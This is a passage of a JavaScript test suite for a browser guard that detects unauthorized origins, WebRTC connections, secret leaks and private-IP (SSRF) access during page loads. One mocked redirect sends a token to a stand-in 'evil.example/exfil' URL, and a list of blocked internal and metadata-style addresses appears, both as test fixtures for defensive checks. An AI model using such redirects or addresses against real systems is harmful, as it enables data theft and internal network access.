      stderr: sink,
      playwright: {
        chromium: {
          launch: async () => ({
            newContext: async () => {
              const ctx = new MockContext();
              let activeRouteHandler = null;
              return {
                route: async (_pattern, handler) => {
                  activeRouteHandler = handler;
                },
                newPage: async () => {
                  const p = new MockPage('https://origamitools.com/', ctx);
                  p.goto = async () => {
                    await activeRouteHandler({
                      request: () => ({
                        url: () => 'https://origamitools.com/bounce',
                        method: () => 'GET',
                        headers: () => ({}),
                        allHeaders: async () => ({}),
                      }),
                      abort: async () => {},
                      continue: async () => {},
                      fetch: async (opts = {}) =>
                        !opts.url
                          ? {
                              status: () => 302,
                              headers: () => ({
                                location: 'https://evil.example/exfil?tok=REDIR_SECRET_42',
                              }),
                            }
                          : { status: () => 200, headers: () => ({}) },
                      fulfill: async () => {},
                    });
                    return { status: () => 200 };
                  };
                  p.waitForTimeout = async () => {};
                  return p;
                },
              };
            },
            close: async () => {},
          }),
        },
      },
    }
  );
  assert.equal(redirRes.exitCode, 1);
  const redirJson = JSON.parse(redirOut.join(''));
  assert.equal(redirJson.ok, false);
  assert.equal(
    redirJson.violations.some((v) => v.type === 'unauthorized-origin' && v.origin === 'https://evil.example'),
    true
  );
  assert.equal(
    redirJson.violations.some((v) => v.type === 'secret-marker-leak' && v.marker === 'REDIR_SECRET_42'),
    true
  );

  // 5. Verify CI workflow hardening and committed package-lock.json
  const ciYml = fs.readFileSync(path.join(PKG_ROOT, '.github', 'workflows', 'ci.yml'), 'utf8');
  assert.match(ciYml, /^permissions:\s*\n\s+contents:\s*read/m);
  assert.match(ciYml, /uses:\s*actions\/checkout@[0-9a-f]{40}\s+#\s*v4/);
  assert.match(ciYml, /uses:\s*actions\/setup-node@[0-9a-f]{40}\s+#\s*v4/);
  assert.match(ciYml, /npm ci/);
  assert.equal(fs.existsSync(path.join(PKG_ROOT, 'package-lock.json')), true);
});

test('P1-04: guard.ready awaits async addInitScript and CDP Network.enable before page.goto(), catching initial-load WebRTC', async () => {
  // 1. Direct guard.ready waits for both async addInitScript and CDP Network.enable
  let initDone = false;
  let cdpEnabled = false;
  const ctx1 = new MockContext();
  ctx1.addInitScript = async () => {
    await new Promise((r) => setTimeout(r, 15));
    initDone = true;
  };
  ctx1.newCDPSession = async () => {
    await new Promise((r) => setTimeout(r, 10));
    const cdp = new EventEmitter();
    cdp.send = async (method) => {
      if (method === 'Network.enable') {
        await new Promise((r) => setTimeout(r, 15));
        cdpEnabled = true;
      }
    };
    cdp.detach = async () => {};
    return cdp;
  };
  const page1 = new MockPage('about:blank', ctx1);
  const guard1 = createZeroUploadGuard(page1, { initialOrigin: 'https://origamitools.com' });
  assert.equal(initDone, false);
  assert.equal(cdpEnabled, false);
  await guard1.ready;
  assert.equal(initDone, true);
  assert.equal(cdpEnabled, true);
  assert.equal(guard1.getSummary().ok, true);
  guard1.detach();

  // 2. Unsupported CDP rejection does NOT fail guard.ready or mark coverage incomplete
  const ctxNoCdp = new MockContext();
  ctxNoCdp.newCDPSession = async () => {
    throw new Error('CDP is only supported in Chromium');
  };
  const pageNoCdp = new MockPage('https://origamitools.com/', ctxNoCdp);
  const guardNoCdp = createZeroUploadGuard(pageNoCdp);
  await guardNoCdp.ready;
  await guardNoCdp.flush();
  assert.equal(guardNoCdp.getSummary().ok, true);
  assert.equal(guardNoCdp.getSummary().coverageComplete, true);
  guardNoCdp.detach();

  // 3. runCli awaits guard.ready before page.goto() so initial-load inline new RTCPeerConnection() is caught
  const outChunks = [];
  const sink = { write: () => {} };
  let cliInitFn = null;
  let cliInitArg = null;
  let cliInitReady = false;
  let cliCdpReady = false;
  let gotoSawReady = false;
  const fakeWindow = {
    location: { href: 'https://origamitools.com/webrtc-inline/' },
    RTCPeerConnection: function InlineFakeRTC(cfg) {
      this.cfg = cfg;
    },
  };

  const cliRes = await runCli(['--url', 'https://origamitools.com/webrtc-inline/', '--wait-ms', '0', '--json'], {
    stdout: { write: (s) => outChunks.push(s) },
    stderr: sink,
    playwright: {
      chromium: {
        launch: async () => ({
          newContext: async () => {
            const ctx = new MockContext();
            ctx.addInitScript = async (fn, arg) => {
              await new Promise((r) => setTimeout(r, 20));
              cliInitFn = fn;
              cliInitArg = arg;
              cliInitReady = true;
            };
            ctx.newCDPSession = async () => {
              await new Promise((r) => setTimeout(r, 15));
              const cdp = new EventEmitter();
              cdp.send = async (method) => {
                if (method === 'Network.enable') {
                  await new Promise((r) => setTimeout(r, 10));
                  cliCdpReady = true;
                }
              };
              cdp.detach = async () => {};
              return cdp;
            };
            ctx.newPage = async () => {
              const p = new MockPage('about:blank', ctx);
              p.goto = async (url) => {
                gotoSawReady = cliInitReady && cliCdpReady;
                p._url = url;
                // Simulate browser executing registered init script before inline <script>
                const prevRtc = globalThis.RTCPeerConnection;
                globalThis.RTCPeerConnection = fakeWindow.RTCPeerConnection;
                try {
                  if (cliInitFn) {
                    cliInitFn(cliInitArg);
                    fakeWindow.RTCPeerConnection = globalThis.RTCPeerConnection;
                    fakeWindow[cliInitArg.storeKey] = globalThis[cliInitArg.storeKey];
                    fakeWindow[`${cliInitArg.storeKey}__installed`] =
                      globalThis[`${cliInitArg.storeKey}__installed`];
                  }
                  // Inline page script creates RTCPeerConnection during initial load
                  new fakeWindow.RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.example:19302' }] });
                } finally {
                  if (prevRtc === undefined) delete globalThis.RTCPeerConnection;
                  else globalThis.RTCPeerConnection = prevRtc;
                  if (cliInitArg) {
                    delete globalThis[cliInitArg.storeKey];
                    delete globalThis[`${cliInitArg.storeKey}__installed`];
                  }
                }
                return { status: () => 200 };
              };
              p.evaluate = async (fn, arg) => {
                if (typeof arg === 'string') {
                  const installedKey = `${arg}__installed`;
                  const prevKey = globalThis[arg];
                  const prevInstalled = globalThis[installedKey];
                  globalThis[arg] = fakeWindow[arg];
                  globalThis[installedKey] = fakeWindow[installedKey];
                  try {
                    return fn(arg);
                  } finally {
                    fakeWindow[arg] = globalThis[arg];
                    if (prevKey === undefined) delete globalThis[arg];
                    else globalThis[arg] = prevKey;
                    if (prevInstalled === undefined) delete globalThis[installedKey];
                    else globalThis[installedKey] = prevInstalled;
                  }
                }
                return true;
              };
              p.waitForTimeout = async () => {};
              return p;
            };
            return ctx;
          },
          close: async () => {},
        }),
      },
    },
  });

  assert.equal(gotoSawReady, true, 'page.goto() must wait for guard.ready (addInitScript + CDP Network.enable)');
  assert.equal(cliRes.exitCode, 1);
  const cliSummary = JSON.parse(outChunks.join(''));
  assert.equal(cliSummary.ok, false);
  assert.equal(
    cliSummary.violations.some((v) => v.type === 'unauthorized-webrtc'),
    true
  );
});

test('P1-04: --block-private-ips redirect loop sanitizes cross-origin credentials, preserves same-origin headers, and drops body headers on POST->GET', async () => {
  let routeHandler = null;
  const sink = { write: () => {} };
  await runCli(
    [
      '--url',
      'https://origamitools.com/',
      '--allow-origin',
      'https://cdn.other.example',
      '--block-private-ips',
      '--wait-ms',
      '0',
      '--json',
    ],
    {
      lookup: async () => [{ address: '104.21.0.1', family: 4 }],
      stdout: sink,
      stderr: sink,
      playwright: {
        chromium: {
          launch: async () => ({
            newContext: async () => {
              const ctx = new MockContext();
              return {
                route: async (_pattern, handler) => {
                  routeHandler = handler;
                },
                newPage: async () => {
                  const p = new MockPage('https://origamitools.com/', ctx);
                  p.goto = async () => ({ status: () => 200 });
                  p.waitForTimeout = async () => {};
                  return p;
                },
              };
            },
            close: async () => {},
          }),
        },
      },
    }
  );
  assert.equal(typeof routeHandler, 'function');

  // 1. Cross-origin 302 strips Authorization, Proxy-Authorization, Cookie, Host, pseudo-headers
  //    and keeps them stripped on a subsequent hop back to the original origin
  const crossCalls = [];
  await routeHandler({
    request: () => ({
      url: () => 'https://origamitools.com/start',
      method: () => 'GET',
      headers: () => ({
        Host: 'origamitools.com',
        ':authority': 'origamitools.com',
        Authorization: 'Bearer top-secret',
        'Proxy-Authorization': 'Basic cHJveHk=',
        Cookie: 'session=secret-cookie',
        Referer: 'https://origamitools.com/private/doc?secret=123',
        'X-Trace': 'keep-me',
      }),
      allHeaders: async () => ({
        Host: 'origamitools.com',
        ':authority': 'origamitools.com',
        Authorization: 'Bearer top-secret',
        'Proxy-Authorization': 'Basic cHJveHk=',
        Cookie: 'session=secret-cookie',
        Referer: 'https://origamitools.com/private/doc?secret=123',
        'X-Trace': 'keep-me',
      }),
    }),
    abort: async () => {
      throw new Error('Unexpected abort on public cross-origin redirect');
    },
    continue: async () => {},
    fetch: async (opts = {}) => {
      crossCalls.push(opts);
      if (!opts.url) {
        return { status: () => 302, headers: () => ({ location: 'https://cdn.other.example/hop1' }) };
      }
      if (opts.url === 'https://cdn.other.example/hop1') {
        return { status: () => 302, headers: () => ({ location: 'https://origamitools.com/back' }) };
      }
      return { status: () => 200, headers: () => ({}) };
    },
    fulfill: async () => {},
  });

  assert.equal(crossCalls.length, 3);
  for (const hopCall of [crossCalls[1], crossCalls[2]]) {
    assert.ok(hopCall.headers && typeof hopCall.headers === 'object');
    const lowerKeys = Object.keys(hopCall.headers).map((k) => k.toLowerCase());
    assert.equal(lowerKeys.includes('authorization'), false);
    assert.equal(lowerKeys.includes('proxy-authorization'), false);
    assert.equal(lowerKeys.includes('cookie'), false);
    assert.equal(lowerKeys.includes('host'), false);
    assert.equal(lowerKeys.includes(':authority'), false);
    assert.equal(hopCall.headers['X-Trace'], 'keep-me');
  }
  // Sol P1 #4: Referer is reduced to origin-only on cross-origin HTTPS->HTTPS hop (no path/query leak)
  assert.equal(crossCalls[1].headers.Referer, 'https://origamitools.com/');

  // 1b. HTTPS -> HTTP cross-origin downgrade strips Referer completely
  const downgradeCalls = [];
  await routeHandler({
    request: () => ({
      url: () => 'https://origamitools.com/secure-page',
      method: () => 'GET',
      headers: () => ({ Referer: 'https://origamitools.com/secure-page?token=abc' }),
      allHeaders: async () => ({ Referer: 'https://origamitools.com/secure-page?token=abc' }),
    }),
    abort: async () => {
      throw new Error('Unexpected abort on public downgrade redirect');
    },
    continue: async () => {},
    fetch: async (opts = {}) => {
      downgradeCalls.push(opts);
      if (!opts.url) {
        return { status: () => 302, headers: () => ({ location: 'http://cdn.other.example/insecure' }) };
      }
      return { status: () => 200, headers: () => ({}) };
    },
    fulfill: async () => {},
  });
  assert.equal(downgradeCalls.length, 2);
  assert.equal(
    Object.keys(downgradeCalls[1].headers).map((k) => k.toLowerCase()).includes('referer'),
    false
  );

  // 2. Same-origin 302 drops Host but preserves Authorization, Proxy-Authorization, Cookie, and custom headers
  const sameCalls = [];
  await routeHandler({
    request: () => ({
      url: () => 'https://origamitools.com/same-start',
      method: () => 'GET',
      headers: () => ({
        Host: 'origamitools.com',
        Authorization: 'Bearer same-origin-token',
        'Proxy-Authorization': 'Basic same-proxy',
        Cookie: 'sid=same-origin',
        'X-Custom': 'yes',
      }),
      allHeaders: async () => ({
        Host: 'origamitools.com',
        Authorization: 'Bearer same-origin-token',
        'Proxy-Authorization': 'Basic same-proxy',
        Cookie: 'sid=same-origin',
        'X-Custom': 'yes',
      }),
    }),
    abort: async () => {
      throw new Error('Unexpected abort on same-origin redirect');
    },
    continue: async () => {},
    fetch: async (opts = {}) => {
      sameCalls.push(opts);
      if (!opts.url) {
        return { status: () => 302, headers: () => ({ location: '/same-end' }) };
      }
      return { status: () => 200, headers: () => ({}) };
    },
    fulfill: async () => {},
  });
  assert.equal(sameCalls.length, 2);
  assert.equal(sameCalls[1].url, 'https://origamitools.com/same-end');
  assert.equal(sameCalls[1].headers.Host, undefined);
  assert.equal(sameCalls[1].headers.Authorization, 'Bearer same-origin-token');
  assert.equal(sameCalls[1].headers['Proxy-Authorization'], 'Basic same-proxy');
  assert.equal(sameCalls[1].headers.Cookie, 'sid=same-origin');
  assert.equal(sameCalls[1].headers['X-Custom'], 'yes');

  // 3. POST -> 302 -> GET drops Content-Type and Content-Length and passes postData: ''
  const postCalls = [];
  await routeHandler({
    request: () => ({
      url: () => 'https://origamitools.com/submit',
      method: () => 'POST',
      headers: () => ({
        Host: 'origamitools.com',
        'Content-Type': 'application/json',
        'Content-Length': '15',
        'X-Keep': '1',
      }),
      allHeaders: async () => ({
        Host: 'origamitools.com',
        'Content-Type': 'application/json',
        'Content-Length': '15',
        'X-Keep': '1',
      }),
      postDataBuffer: () => Buffer.from('{"hello":"ok!"}', 'utf8'),
    }),
    abort: async () => {
      throw new Error('Unexpected abort on POST->GET redirect');
    },
    continue: async () => {},
    fetch: async (opts = {}) => {
      postCalls.push(opts);
      if (!opts.url) {
        return { status: () => 302, headers: () => ({ location: '/done' }) };
      }
      return { status: () => 200, headers: () => ({}) };
    },
    fulfill: async () => {},
  });
  assert.equal(postCalls.length, 2);
  assert.equal(postCalls[1].method, 'GET');
  assert.equal(postCalls[1].postData, '');
  const postLowerKeys = Object.keys(postCalls[1].headers).map((k) => k.toLowerCase());
  assert.equal(postLowerKeys.includes('content-type'), false);
  assert.equal(postLowerKeys.includes('content-length'), false);
  assert.equal(postLowerKeys.includes('host'), false);
  assert.equal(postCalls[1].headers['X-Keep'], '1');
});

test('P1-04: isPrivateIp blocks CGNAT, benchmark, multicast/reserved, NAT64, and 6to4 while allowing public IPs', () => {
  const newlyBlocked = [
    '100.100.100.200',
    '100.64.0.1',
    '100.127.255.254',
    '198.18.0.1',
    '198.19.255.254',
    '224.0.0.1',
    '240.0.0.1',
    '255.255.255.255',
    '::ffff:100.100.100.200',
    '::ffff:198.18.0.1',
    '64:ff9b::169.254.169.254',
    '64:ff9b::10.0.0.1',
    '2002:7f00:1::1',
    '2002:a9fe:a9fe::1',
  ];
  for (const ip of newlyBlocked) {
    assert.equal(isPrivateIp(ip), true, `Expected ${ip} to be blocked as private/non-public`);
  }

  const publicIps = [
    '100.63.255.255',
    '100.128.0.1',
    '104.21.0.1',
    '198.17.255.255',
    '198.20.0.1',
    '223.255.255.254',
    '2606:4700:4700::1111',
  ];
  for (const ip of publicIps) {
    assert.equal(isPrivateIp(ip), false, `Expected ${ip} to be allowed as public`);
  }
});
